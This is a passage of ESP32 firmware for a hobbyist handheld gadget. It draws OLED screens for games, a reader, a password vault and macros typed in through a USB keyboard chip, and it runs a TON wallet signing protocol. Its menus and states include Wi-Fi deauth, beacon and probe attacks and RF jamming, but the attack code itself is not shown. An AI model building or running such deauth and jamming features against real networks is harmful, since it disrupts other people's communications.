    u8g2.firstPage();
    do {
        if (!pet.alive) {
            u8g2.setFont(u8g2_font_10x20_t_cyrillic);
            u8g2.setCursor(15, 25); u8g2.print("Умер...");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(10, 45); u8g2.print("Enter - новый");
            u8g2.setCursor(10, 58); u8g2.print("Back - выход");
            return;
        }
        drawPetSprite(2, 8, pet.hunger, pet.happy, pet.sleeping);
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(60, 14); u8g2.print(pet.sleeping ? "Спит" : "Бодр");
        u8g2.setCursor(60, 26); u8g2.print("Н:");
        u8g2.drawFrame(72, 18, 50, 8);
        u8g2.drawBox(72, 18, map(pet.hunger, 0, 100, 0, 50), 8);
        u8g2.setCursor(60, 38); u8g2.print("С:");
        u8g2.drawFrame(72, 30, 50, 8);
        u8g2.drawBox(72, 30, map(pet.happy, 0, 100, 0, 50), 8);
        u8g2.setCursor(60, 50); u8g2.print("Э:");
        u8g2.drawFrame(72, 42, 50, 8);
        u8g2.drawBox(72, 42, map(pet.energy, 0, 100, 0, 50), 8);
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(60, 60);
        u8g2.print("Возр: "); u8g2.print(pet.ageMin); u8g2.print(" мин");
        const char* actions[] = {"F", "P", "S", "C"};
        for (int i = 0; i < 4; i++) {
            int x = 2 + i * 14;
            if (i == petMenuIdx) {
                u8g2.drawBox(x - 1, 55, 13, 9);
                u8g2.setDrawColor(0);
                u8g2.setCursor(x + 3, 63); u8g2.print(actions[i]);
                u8g2.setDrawColor(1);
            } else {
                u8g2.setCursor(x + 3, 63); u8g2.print(actions[i]);
            }
        }
    } while (u8g2.nextPage());
}
void drawMacroList() {
    u8g2.firstPage();
    do {
        if (macroCount == 0) {
            u8g2.setFont(u8g2_font_10x20_t_cyrillic);
            u8g2.setCursor(10, 30); u8g2.print("Нет макросов");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(6, 52); u8g2.print("/macro/ пустая");
            u8g2.setCursor(6, 64); u8g2.print("Загрузите через Web");
        } else if (macroSending) {
            u8g2.setFont(u8g2_font_9x15_t_cyrillic);
            u8g2.setCursor(10, 20); u8g2.print("Отправка...");
            int barX = 4, barY = 32, barW = 120, barH = 12;
            u8g2.drawFrame(barX, barY, barW, barH);
            int fillW = (macroCharsTotal > 0)
                ? (int)((long)macroCharsSent * (barW - 2) / macroCharsTotal) : 0;
            if (fillW > 0) u8g2.drawBox(barX+1, barY+1, fillW, barH-2);
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(4, 58);
            u8g2.print(macroCharsSent); u8g2.print(" / "); u8g2.print(macroCharsTotal);
        } else {
            static String names[MAX_MACROS];
            static const char* ptrs[MAX_MACROS];
            for (int i = 0; i < macroCount; i++) {
                String s = macroFiles[i];
                if (s.length() > 11) s = s.substring(0, 11);
                names[i] = s;
                ptrs[i] = names[i].c_str();
            }
            drawMenuPageWithIndex(menuMacro, ptrs, macroCount, &macroIndex, "Макросы");
        }
    } while (u8g2.nextPage());
}
void drawPinEntry() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_10x20_t_cyrillic);
        u8g2.setCursor(20, 20); u8g2.print("PIN:");
        for (int i = 0; i < 4; i++) {
            int x = 22 + i * 22;
            if (i == pinCursor) {
                u8g2.drawBox(x - 2, 28, 18, 22);
                u8g2.setDrawColor(0);
                u8g2.setCursor(x + 2, 46); u8g2.print(pinDigits[i]);
                u8g2.setDrawColor(1);
            } else {
                u8g2.setCursor(x + 2, 46); u8g2.print(pinDigits[i]);
            }
        }
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(2, 60); u8g2.print("Up/Dn-циф  Ent-OK");
    } while (u8g2.nextPage());
}
void drawPasswordList() {
    u8g2.firstPage();
    do {
        if (vaultCount == 0) {
            u8g2.setFont(u8g2_font_10x20_t_cyrillic);
            u8g2.setCursor(10, 30); u8g2.print("Пусто");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(6, 52); u8g2.print("Добавьте через Web");
        } else {
            static String names[MAX_PASSWORDS];
            static const char* ptrs[MAX_PASSWORDS];
            for (int i = 0; i < vaultCount; i++) {
                String s = vault[i].name;
                if (s.length() > 11) s = s.substring(0, 11);
                names[i] = s;
                ptrs[i] = names[i].c_str();
            }
            drawMenuPageWithIndex(menuVault, ptrs, vaultCount, &vaultIndex, "Пароли");
            u8g2.setFont(u8g2_font_5x8_t_cyrillic);
            u8g2.setCursor(0, 64); u8g2.print("Enter = отправить в ПК");
        }
    } while (u8g2.nextPage());
}
void drawPasswordSent() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(10, 25); u8g2.print("Отправлено:");
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        String n = lastSentName;
        if (n.length() > 18) n = n.substring(0, 18);
        u8g2.setCursor(10, 44); u8g2.print(n);
        u8g2.setCursor(10, 58); u8g2.print("Нажмите любую");
    } while (u8g2.nextPage());
}
void drawWifiMenu() {
    u8g2.firstPage();
    do { drawMenuPageWithIndex(menuWifi, wifiMenuItems, wifiMenuCount, &wifiMenuIdx, "Wi-Fi"); }
    while (u8g2.nextPage());
}
void drawWifiScanning() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_10x20_t_cyrillic);
        u8g2.setCursor(10, 25); u8g2.print("Сканирую");
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        unsigned long t = (millis() - lastScanStart) / 1000;
        u8g2.setCursor(10, 45); u8g2.print(t); u8g2.print(" сек...");
        u8g2.setCursor(10, 58); u8g2.print("Back - отмена");
    } while (u8g2.nextPage());
}
void drawWifiList() {
    u8g2.firstPage();
    do {
        if (wifiListCount == 0) {
            static const char* const empty[] = { "Пусто" };
            drawToolSubMenuPage("Wi-Fi сети", empty, 1, 0);
        } else {
            static String names[MAX_WIFI];
            static const char* ptrs[MAX_WIFI];
            for (int i = 0; i < wifiListCount; i++) {
                String ssid = wifiList[i].ssid;
                if (ssid.length() > 6) ssid = ssid.substring(0, 6);
                if (ssid.length() == 0) ssid = "<?>";
                names[i] = ssid + (wifiList[i].encrypted ? " *" : " o");
                names[i] += " ch" + String(wifiList[i].ch) + " " + String(wifiList[i].rssi);
                ptrs[i] = names[i].c_str();
            }
            menuWifiNetworks.selectedIndex = wifiListSelect;
            drawMenuPageWithIndex(menuWifiNetworks, ptrs, wifiListCount, &wifiListSelect, "Wi-Fi сети");
        }
    } while (u8g2.nextPage());
}
void drawWifiAction() {
    u8g2.firstPage();
    do { drawMenuPageWithIndex(menuAttack, attackMenuItems, attackMenuCount, &attackMenuIdx, "Wi-Fi режимы"); }
    while (u8g2.nextPage());
}
void drawAttackRunning() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(0, 15); u8g2.print("АТАКА");
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        char buf[24];
        strncpy(buf, attackMenuItems[attackMenuIdx], sizeof(buf) - 1);
        buf[sizeof(buf) - 1] = 0;
        u8g2.setCursor(0, 30); u8g2.print(buf);
        u8g2.setCursor(0, 45); u8g2.print("ch:"); u8g2.print(attackChannel);
        u8g2.setCursor(0, 58); u8g2.print("pkt:"); u8g2.print(attackPackets);
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(100, 58); u8g2.print("e:"); u8g2.print(lastAttackErr);
        u8g2.setCursor(0, 64); u8g2.print("Back/Enter - стоп");
    } while (u8g2.nextPage());
}
void drawWifiGraphCh() {
    u8g2.firstPage();
    do {
        for (int i = 0; i < 13; i++) {
            int x = 2 + (i * 9);
            int h = map(wifiChannelLoad[i], 0, 100, 0, 46);
            u8g2.drawFrame(x, 8, 7, 48);
            u8g2.drawBox(x, 56 - h, 7, h);
        }
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 64); u8g2.print("1  3  5  7  9 11 13");
    } while (u8g2.nextPage());
}
void drawWifiGraphTime() {
    u8g2.firstPage();
    do {
        for (int i = 0; i < 64; i++) {
            int idx = (activityIdx + i) % 64;
            int h = map(activityHistory[idx], 0, 255, 0, 56);
            u8g2.drawVLine(2 + i * 2, 60 - h, h);
        }
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 64); u8g2.print("<- 64 скана     сейчас");
    } while (u8g2.nextPage());
}
void drawWifiNumbers() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(0, 18); u8g2.print("Сетей: "); u8g2.print(wifiNetworkCount);
        u8g2.setCursor(0, 38); u8g2.print("Канал: "); u8g2.print(recommendChannel());
        u8g2.setCursor(0, 58); u8g2.print("RAM: "); u8g2.print(ESP.getFreeHeap()/1024); u8g2.print("K");
    } while (u8g2.nextPage());
}
void drawVisualMenu() {
    u8g2.firstPage();
    do {
        menuVisual.selectedIndex = (int)visualType;
        drawMenuPageWithIndex(menuVisual, visualNames, visualCount, nullptr, "Визуал");
    } while (u8g2.nextPage());
}

void drawMainMenu() {
    static const char* menuNames[16];
    for (int i = 0; i < totalMenuItems; i++) menuNames[i] = menuItems[i]->getName().c_str();
    u8g2.firstPage();
    do { drawMenuPageWithIndex(menuMain, menuNames, totalMenuItems, &menuIndex, "Главное меню"); }
    while (u8g2.nextPage());
}
void drawReaderList() {
    u8g2.firstPage();
    do {
        if (bookCount == 0) {
            u8g2.setFont(u8g2_font_10x20_t_cyrillic);
            u8g2.setCursor(10, 30); u8g2.print("Нет книг");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(6, 52); u8g2.print("Загрузите через Web");
        } else {
            static String names[MAX_FILES];
            static const char* ptrs[MAX_FILES];
            for (int i = 0; i < bookCount; i++) {
                String s = bookFiles[i];
                if (s.length() > 11) s = s.substring(0, 11);
                names[i] = s;
                ptrs[i] = names[i].c_str();
            }
            drawMenuPageWithIndex(menuReader, ptrs, bookCount, &bookIndex, "Книги");
        }
    } while (u8g2.nextPage());
}
void drawReaderView() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        for (int i = 0; i < 5; i++) {
            int idx = bookLineOffset + i;
            if (idx >= currentBookLineCount) break;
            u8g2.setCursor(0, 11 + (i * 11));
            String line = currentBookLines[idx];
            if (line.length() > 20) line = line.substring(0, 20);
            u8g2.print(line);
        }
        u8g2.drawFrame(124, 0, 4, 64);
        int pos = (currentBookLineCount > 0)
            ? map(bookLineOffset, 0, currentBookLineCount, 0, 60) : 0;
        u8g2.drawBox(124, pos, 4, 8);
    } while (u8g2.nextPage());
}
void drawGamesMenu() {
    u8g2.firstPage();
    do { drawMenuPageWithIndex(menuGames, gamesItems, 5, &monView, "Игры"); }
    while (u8g2.nextPage());
}
void drawWeb() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(0, 14); u8g2.print("Web Control");
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(0, 29);
        if (WiFi.status() == WL_CONNECTED) u8g2.print(WiFi.localIP());
        else { u8g2.print(webSsid); u8g2.print("..."); }
        u8g2.setCursor(0, 43); u8g2.print("AP: cheatalka");
        u8g2.setCursor(0, 55); u8g2.print("http://192.168.4.1");
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 64); u8g2.print("Back: menu, сервер работает");
    } while (u8g2.nextPage());
}
void drawCoprocMenu() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(0, 14); u8g2.print("> Копроц");
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(0, 28);
        u8g2.print("Stick: "); u8g2.print(coprocOnline ? "ONLINE" : "OFFLINE");
        u8g2.setCursor(0, 42);
        u8g2.print("Render: "); u8g2.print((useCoprocessor && coprocOnline) ? "Stick" : "Wemos");
        u8g2.setCursor(0, 56);
        u8g2.print("Tasks: "); u8g2.print(coprocTasksDone);
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 64);
        u8g2.print("Ent:connect Up:sw Dn:SHA");
    } while (u8g2.nextPage());
}

// ---------- WoL экраны ----------
void drawWolNetworks() {
    u8g2.firstPage();
    do {
        if (wolNetworkCount == 0) {
            static const char* const empty[] = { "Нет сетей", "Добавь через Web" };
            drawToolSubMenuPage("Сети WoL", empty, 2, 0);
        } else {
            static String names[WOL_MAX_NETWORKS];
            static const char* ptrs[WOL_MAX_NETWORKS];
            for (int i = 0; i < wolNetworkCount; i++) {
                String s = wolNetworks[i].ssid;
                if (s.length() > 11) s = s.substring(0, 11);
                names[i] = s;
                ptrs[i] = names[i].c_str();
            }
            drawMenuPageWithIndex(menuWolNetworks, ptrs, wolNetworkCount, &wolNetworkIdx, "Сети WoL");
        }
    } while (u8g2.nextPage());
}
void drawWolMenu() {
    u8g2.firstPage();
    do {
        drawMenuPageWithIndex(menuWol, wolMenuItems, wolMenuCount, &wolMenuIdx, "WoL");
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 64); u8g2.print("Back: к сетям");
    } while (u8g2.nextPage());
}
void drawWolConnecting() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(10, 30); u8g2.print("Connect...");
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(10, 50); u8g2.print(wolNetworks[wolNetworkIdx].ssid);
    } while (u8g2.nextPage());
}
void drawWolScan() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(0, 14); u8g2.print("Scanning...");
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(0, 30); u8g2.print("Найдено: "); u8g2.print(wolDeviceCount);
        u8g2.setCursor(0, 44);
        u8g2.print("Прогресс: "); u8g2.print(wolScanCurrentIp); u8g2.print("/254");
        int barW = 122;
        int fill = (wolScanCurrentIp * barW) / 254;
        u8g2.drawFrame(0, 48, barW, 8);
        if (fill > 0) u8g2.drawBox(0, 48, fill, 8);
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 63);
        u8g2.print("Back/Enter - стоп и к найденным");
    } while (u8g2.nextPage());
}
void drawWolDevices() {
    u8g2.firstPage();
    do {
        if (wolDeviceCount == 0) {
            static const char* const empty[] = { "Ничего не найдено" };
            drawToolSubMenuPage("Устройства", empty, 1, 0);
        } else {
            static String names[WOL_MAX_DEVICES];
            static const char* ptrs[WOL_MAX_DEVICES];
            for (int i = 0; i < wolDeviceCount; i++) {
                String s = wolDevices[i].ip.toString();
                if (s.length() > 11) s = s.substring(0, 11);
                names[i] = s;
                ptrs[i] = names[i].c_str();
            }
            drawMenuPageWithIndex(menuWolDevices, ptrs, wolDeviceCount, &wolDeviceIdx, "Устройства");
            u8g2.setFont(u8g2_font_5x8_t_cyrillic);
            u8g2.setCursor(0, 63);
            u8g2.print(wolDevices[wolDeviceIdx].macStr);
        }
    } while (u8g2.nextPage());
}
void drawWolSaved() {
    u8g2.firstPage();
    do {
        if (wolSavedCount == 0) {
            static const char* const empty[] = { "Список пуст", "Сначала сделайте скан" };
            drawToolSubMenuPage("Сохранённые", empty, 2, 0);
        } else {
            static String names[WOL_MAX_DEVICES];
            static const char* ptrs[WOL_MAX_DEVICES];
            for (int i = 0; i < wolSavedCount; i++) {
                String s = wolSavedDevices[i].ip.toString();
                if (s.length() > 11) s = s.substring(0, 11);
                names[i] = s;
                ptrs[i] = names[i].c_str();
            }
            drawMenuPageWithIndex(menuWolSaved, ptrs, wolSavedCount, &wolSavedIdx, "Сохранённые");
            u8g2.setFont(u8g2_font_5x8_t_cyrillic);
            u8g2.setCursor(0, 63);
            u8g2.print(wolSavedDevices[wolSavedIdx].macStr);
        }
    } while (u8g2.nextPage());
}

void drawSettings() {
    String items[3];
    static const char* ptrs[3];
    items[0] = "Яркость ";
    items[0] += brightness;
    items[1] = "Таймаут ";
    if (screenTimeoutMs == 0) items[1] += "off";
    else {
        items[1] += String(screenTimeoutMs / 1000);
        items[1] += "s";
    }
    items[2] = "Копроц ";
    items[2] += useCoprocessor ? "ON" : "OFF";
    for (int i = 0; i < 3; i++) ptrs[i] = items[i].c_str();

    u8g2.firstPage();
    do {
        drawMenuPageWithIndex(menuSettings, ptrs, 3, &settingsParam, "Настройки");
        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 63);
        u8g2.print("Ent:next  Up/Dn:change");
    } while (u8g2.nextPage());
}

// ==================== BLE REMOTE экран ====================
// Если в ble_remote.h другое имя функции статуса — замените bleRemoteIsConnected()
void drawBleRemote() {
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
        u8g2.setCursor(0, 14);
        u8g2.print("BT Remote");

        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(0, 30);
        u8g2.print("Status: ");
        u8g2.print(bleRemoteIsConnected() ? "connected" : "waiting");

        u8g2.setCursor(0, 44);
        u8g2.print("Dn:next  Up:prev");
        u8g2.setCursor(0, 56);
        u8g2.print("Ent:like Ent^:vol");

        u8g2.setFont(u8g2_font_5x8_t_cyrillic);
        u8g2.setCursor(0, 64);
        u8g2.print("Back - выход");
    } while (u8g2.nextPage());
}

void drawCurrentScreen() {
    switch (state) {
        case ST_MENU:            drawPageMenu();          break;
        case ST_WIFI_MENU:       drawWifiMenu();          break;
        case ST_WIFI_SCANNING:   drawWifiScanning();      break;
        case ST_WIFI_LIST:       drawWifiList();          break;
        case ST_WIFI_ACTION:     drawWifiAction();        break;
        case ST_WIFI_DEAUTH:
        case ST_WIFI_BEACON:
        case ST_WIFI_PROBE:      drawAttackRunning();     break;
        case ST_WIFI_GRAPH_CH:   drawWifiGraphCh();       break;
        case ST_WIFI_GRAPH_TIME: drawWifiGraphTime();     break;
        case ST_WIFI_NUM:        drawWifiNumbers();       break;
        case ST_READER_LIST:     drawReaderList();        break;
        case ST_READER_VIEW:     drawReaderView();        break;
        case ST_GAMES_MENU:      drawGamesMenu();         break;
        case ST_GAME_SNAKE:      drawSnake();             break;
        case ST_GAME_REACTION:   drawReaction();          break;
        case ST_GAME_DICE:       drawDice();              break;
        case ST_GAME_FLAPPY:     drawFlappy();            break;
        case ST_GAME_TAMAGOCHI:  drawTamagotchi();        break;
        case ST_MACRO_LIST:      drawMacroList();         break;
        case ST_PIN_ENTRY:       drawPinEntry();          break;
        case ST_COPROC_MENU:     drawCoprocMenu();        break;
        case ST_WOL_NETWORKS:    drawWolNetworks();       break;
        case ST_WOL_MENU:        drawWolMenu();           break;
        case ST_WOL_SCAN:        drawWolScan();           break;
        case ST_WOL_DEVICES:     drawWolDevices();        break;
        case ST_WOL_SAVED:       drawWolSaved();          break;
        case ST_PASSWORD_LIST:   drawPasswordList();      break;
        case ST_PASSWORD_SENT:   drawPasswordSent();      break;
        case ST_VISUAL_MENU:     drawVisualMenu();        break;
        case ST_VISUAL_RUN:      break;
        case ST_WEB:             drawWeb();               break;
        case ST_WALLET:
#if defined(TON_WALLET_ENABLE) && TON_WALLET_ENABLE
            ton_wallet_ui_draw();
#endif
            break;
        case ST_SETTINGS:        drawSettings();          break;
        case ST_NRF_MENU:                                  break;
        case ST_NRF_SPECTRUM:                             break;
        case ST_NRF_SNIFFER:                              break;
        case ST_NRF_JAM:                                  break;
        case ST_NRF_LOCATOR:                              break;

        case ST_BLE_REMOTE:      drawBleRemote();         break;
        case ST_IR_MENU:                                  break;  // рисуется в case
        case ST_IR_BRAND:                                 break;
        case ST_IR_CODE:                                  break;
        case ST_CC1101_MENU:                              break;
        case ST_CC1101_RX:                                break;
        case ST_CC1101_JAM:                               break;
        case ST_CC1101_SPEC:                              break;
        case ST_CC1101_CAP:                               break;
        case ST_CC1101_ANALYZER:                          break;
    }
}

// ==================== ЧИТАЛКА ====================
void loadBookList() {
    bookCount = 0;
    File dir = LittleFS.open("/books");
    if (!dir) return;
    File entry = dir.openNextFile();
    while (entry && bookCount < MAX_FILES) {
        String name = entry.name();
        int lastSlash = name.lastIndexOf('/');
        if (lastSlash >= 0) name = name.substring(lastSlash + 1);
        if (name.endsWith(".txt") || name.endsWith(".TXT"))
            bookFiles[bookCount++] = name;
        entry = dir.openNextFile();
    }
    dir.close();
}
void loadBookContent(const String& filename) {
    currentBookLineCount = 0;
    bookLineOffset = 0;
    File f = LittleFS.open("/books/" + filename, "r");
    if (!f) return;
    String line = "";
    while (f.available() && currentBookLineCount < MAX_LINES) {
        char c = f.read();
        if (c == '\n') { currentBookLines[currentBookLineCount++] = line; line = ""; }
        else if (c != '\r') line += c;
    }
    if (line.length() > 0 && currentBookLineCount < MAX_LINES)
        currentBookLines[currentBookLineCount++] = line;
    f.close();
}

#if defined(TON_WALLET_ENABLE) && TON_WALLET_ENABLE && defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
static void walletSelftestReport(const char *name, bool pass) {
    Serial.printf("[wallet-selftest] %s %s\n", name, pass ? "PASS" : "FAIL");
}
#endif

// ==================== SETUP ====================
void setup() {
    Serial.begin(115200);
    delay(300);

    // Early OLED init: the display must come up immediately. The wallet
    // self-test is on-demand only (CLI 'h'), never on the boot path, so
    // boot stays fast in every build. Splash = boot in progress.
    Wire.begin(OLED_SDA, OLED_SCL, 800000);
    u8g2.setBusClock(800000);
    u8g2.begin();
    Wire.setClock(800000);
    u8g2.enableUTF8Print();
    u8g2.setContrast(brightness);  // default 100 until loadSettings()
    u8g2.setPowerSave(0);
    u8g2.firstPage();
    do {
        u8g2.setFont(u8g2_font_6x12_t_cyrillic);
        u8g2.setCursor(2, 16);
        u8g2.print("Загрузка...");
        u8g2.setCursor(2, 32);
        u8g2.print("init");
    } while (u8g2.nextPage());

// NOTE: the wallet self-test intentionally does NOT run here. It blocks
// for minutes (PBKDF2 100k x2 + RNG properties) and kept USB/CLI/buttons
// dead after every reconnect. Run it on demand via serial CLI 'h'.
#if defined(TON_WALLET_ENABLE) && TON_WALLET_ENABLE
    // Read-only presence check (no NVS writes) for boot diagnostics.
    Serial.printf("[wallet] exists=%d\n", ton_wallet_exists() ? 1 : 0);
#endif

    esp_reset_reason_t rreason = esp_reset_reason();
    if (rreason == ESP_RST_DEEPSLEEP)
        Serial.println(F("\n[boot] wake from deep sleep"));
    else
        Serial.printf("\nStarting Cheatalka (ESP32-C3) v%s...\n", FW_VERSION);

    pinMode(BTN_BACK, INPUT_PULLUP);
    analogReadResolution(12);
    analogSetPinAttenuation(LADDER_PIN, ADC_11db);

    if (!LittleFS.begin()) { LittleFS.format(); LittleFS.begin(); }
    if (!LittleFS.exists("/books"))  LittleFS.mkdir("/books");
    if (!LittleFS.exists("/config")) LittleFS.mkdir("/config");
    if (!LittleFS.exists("/macro"))  LittleFS.mkdir("/macro");
    if (!LittleFS.exists("/vault"))  LittleFS.mkdir("/vault");

    loadSettings();
    loadScores();
    loadPin();
    loadVault();
    petInit();
    currentContrast = brightness;

    // OLED is already initialized at the top of setup(); re-apply the
    // brightness loaded from settings.
    u8g2.setContrast(brightness);
    u8g2.setPowerSave(0);

    // CH9329 на UART0: только TX=GPIO21.
    // RX (GPIO20) НЕ подключаем — этот пин нужен SPI как MOSI для NRF24/CC1101.
    // Библиотека CH9329 ответы не читает, ей хватает TX.
    Serial0.begin(9600, SERIAL_8N1, -1, 21);  // RX отключён, TX=GPIO21
    CH9329_Keyboard.begin(Serial0);
    delay(200);
    Serial.println(F("CH9329 ready (UART0 TX=21, RX off -> GPIO20 = SPI MOSI)"));

    WiFi.persistent(false);
    WiFi.mode(WIFI_OFF);
    wifiActive = false;

    coproc_setup();
    irSetup();
    if (!cc1101Init()) {
        Serial.println(F("[CC1101] Init failed, continuing without it"));
    }
    ccLoadCapturesJson();
    if (nrfInit()) {
        nrfShutdown();
    }

    randomSeed(micros());
    loadBookList();
    loadMacroList();
    wolLoadNetworks();
    wolLoadDevices();

    lastActivityMs = millis();
    screenOn = true;

    // BLE GATT transport (Nordic UART Service) carrying the same TN frame
    // protocol as the serial link. Advertises as "ValetBoard". This is a byte
    // pipe only: it adds no commands and never confirms/signs remotely.
    if (ble_transport_begin()) {
        Serial.println(F("[ble] ValetBoard GATT transport up"));
    } else {
        Serial.println(F("[ble] transport init failed (continuing serial-only)"));
    }

    Serial.println(F("Ready"));
}

#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
static const char *cliStateName(AppState s) {
    switch (s) {
        case ST_MENU:     return "MENU";
        case ST_WALLET:   return "WALLET";
        case ST_SETTINGS: return "SETTINGS";
        default:          return "OTHER";
    }
}
#endif

#include "wallet/ton_address.h"
#include "wallet/ton_boc.h"
#include "wallet/ton_keys.h"
#include "wallet/ton_message.h"

// --- Offline signing transport (Etapa B): CRC16-framed protocol over
// USB CDC serial. Frame: 'T','N', ver=1, cmd, id, len(u16 LE), payload,
// crc16-CCITT-FALSE (init 0xFFFF) over ver..payload, LE. Commands:
// 0x01 PING -> 0x81, 0x02 GET_ADDRESS -> 0x82 [ver,wc,hash32],
// 0x03 SIGN_TX (BoC) -> 0x83 SIGN_RESULT [sig64|bodyhash32] after the
// on-device review, 0x84 REJECTED, 0x85 TIMEOUT, 0x86 ERR_PARSE [code].
static uint16_t fr_crc16_update(uint16_t crc, const uint8_t *data, size_t len) {
    for (size_t i = 0; i < len; i++) {
        crc ^= (uint16_t)((uint16_t)data[i] << 8);
        for (int b = 0; b < 8; b++)
            crc = (crc & 0x8000u) ? (uint16_t)((crc << 1) ^ 0x1021u)
                                  : (uint16_t)(crc << 1);
    }
    return crc;
}

static uint16_t fr_crc16(const uint8_t *data, size_t len) {
    return fr_crc16_update(0xFFFFu, data, len);
}

// Largest payload fr_send() will also mirror to the BLE GATT transport. The
// protocol's own responses are far smaller (PONG=4, GET_ADDRESS=70,
// SIGN_RESULT=96); anything larger still goes out over Serial, it is just not
// copied to BLE. Keeps the stack frame in fr_send small and bounded.
#define FR_BLE_MAX_PAYLOAD 256

static void fr_send(uint8_t cmd, uint8_t id, const uint8_t *payload, uint16_t len) {
    uint8_t hdr[7] = {(uint8_t)'T', (uint8_t)'N', 1, cmd, id,
                      (uint8_t)(len & 0xFF), (uint8_t)(len >> 8)};
    uint16_t crc = fr_crc16(hdr + 2, 5);
    if (payload && len) crc = fr_crc16_update(crc, payload, len);
    Serial.write(hdr, 7);
    if (payload && len) Serial.write(payload, len);
    uint8_t cb[2] = {(uint8_t)(crc & 0xFF), (uint8_t)(crc >> 8)};
    Serial.write(cb, 2);

    // Mirror the exact same frame bytes to the BLE GATT transport. This is a
    // no-op unless a central is connected and subscribed; Serial behaviour is
    // unchanged either way. No frame payload is logged.
    if (len <= FR_BLE_MAX_PAYLOAD) {
        uint8_t frame[7 + FR_BLE_MAX_PAYLOAD + 2];
        uint16_t off = 0;
        memcpy(frame + off, hdr, 7);
        off += 7;
        if (payload && len) {
            memcpy(frame + off, payload, len);
            off += len;
        }
        memcpy(frame + off, cb, 2);
        off += 2;
        ble_transport_enqueue_tx(frame, off);
    }
}

static void fr_send_err(uint8_t id, uint8_t code) {
    uint8_t pl[1] = {code};
    fr_send(0x86, id, pl, 1);
}

static uint8_t fr_state = 0;  // 0 idle, 1 magic2, 2 header, 3 payload, 4 crc
static uint8_t fr_hdr[5];
static uint16_t fr_pos = 0;
static uint16_t fr_len = 0;
static uint8_t fr_payload[TON_BOC_MAX_LEN];
static uint16_t fr_crc_recv = 0;
static uint8_t fr_crc_pos = 0;
static unsigned long fr_last_ms = 0;
static bool fr_resp_pending = false;
static uint8_t fr_resp_id = 0;

static void fr_handle(uint8_t cmd, uint8_t id, uint8_t *pl, uint16_t len) {
    if (cmd == 0x01) {  // PING
        fr_send(0x81, id, (const uint8_t *)"PONG", 4);
        return;
    }
    if (cmd == 0x02) {  // GET_ADDRESS
        TonWalletPublic pub;
        bool ok = false;
#if defined(TON_WALLET_SELFTEST_RUN) && TON_WALLET_SELFTEST_RUN
        if (ton_wallet_load_public_ns("wtest", &pub)) {
            ok = true;
        } else
#endif
        if (ton_wallet_exists() && ton_wallet_load_public(&pub)) {
            ok = true;
        }
        if (!ok) {
            fr_send_err(id, 250);
            return;
        }
        uint8_t resp[70];
        resp[0] = 5;
        resp[1] = (uint8_t)(int8_t)pub.workchain;
        memcpy(resp + 2, pub.addr_hash, 32);
        memcpy(resp + 34, pub.pubkey, 32);  // public key for state-init wrapping
        {
            int32_t net = TON_NETWORK_GLOBAL_ID;  // -239 mainnet, -3 testnet
            memcpy(resp + 66, &net, 4);
        }
        fr_send(0x82, id, resp, 70);
        ton_secure_wipe(&pub, sizeof(pub));
        return;
    }
    if (cmd == 0x03) {  // SIGN_TX
        if (fr_resp_pending) {
            fr_send_err(id, 5);
            return;
        }
        // Wake the display so the review/timeout logic (which runs in
        // the wallet tick) is not frozen behind screenOn=false.
        screenOn = true;
        u8g2.setPowerSave(0);
        u8g2.setContrast(brightness);
        lastActivityMs = millis();
        if (state != ST_WALLET) {
            ton_wallet_ui_enter();
            state = ST_WALLET;
            needsRedraw = true;
        }
        // Payload: [recipient_uninit byte][unsigned BoC]
        bool recip_uninit = false;
        const uint8_t *boc_pl = pl;
        uint16_t boc_len = len;
        if (len >= 2) {
            recip_uninit = pl[0] != 0;
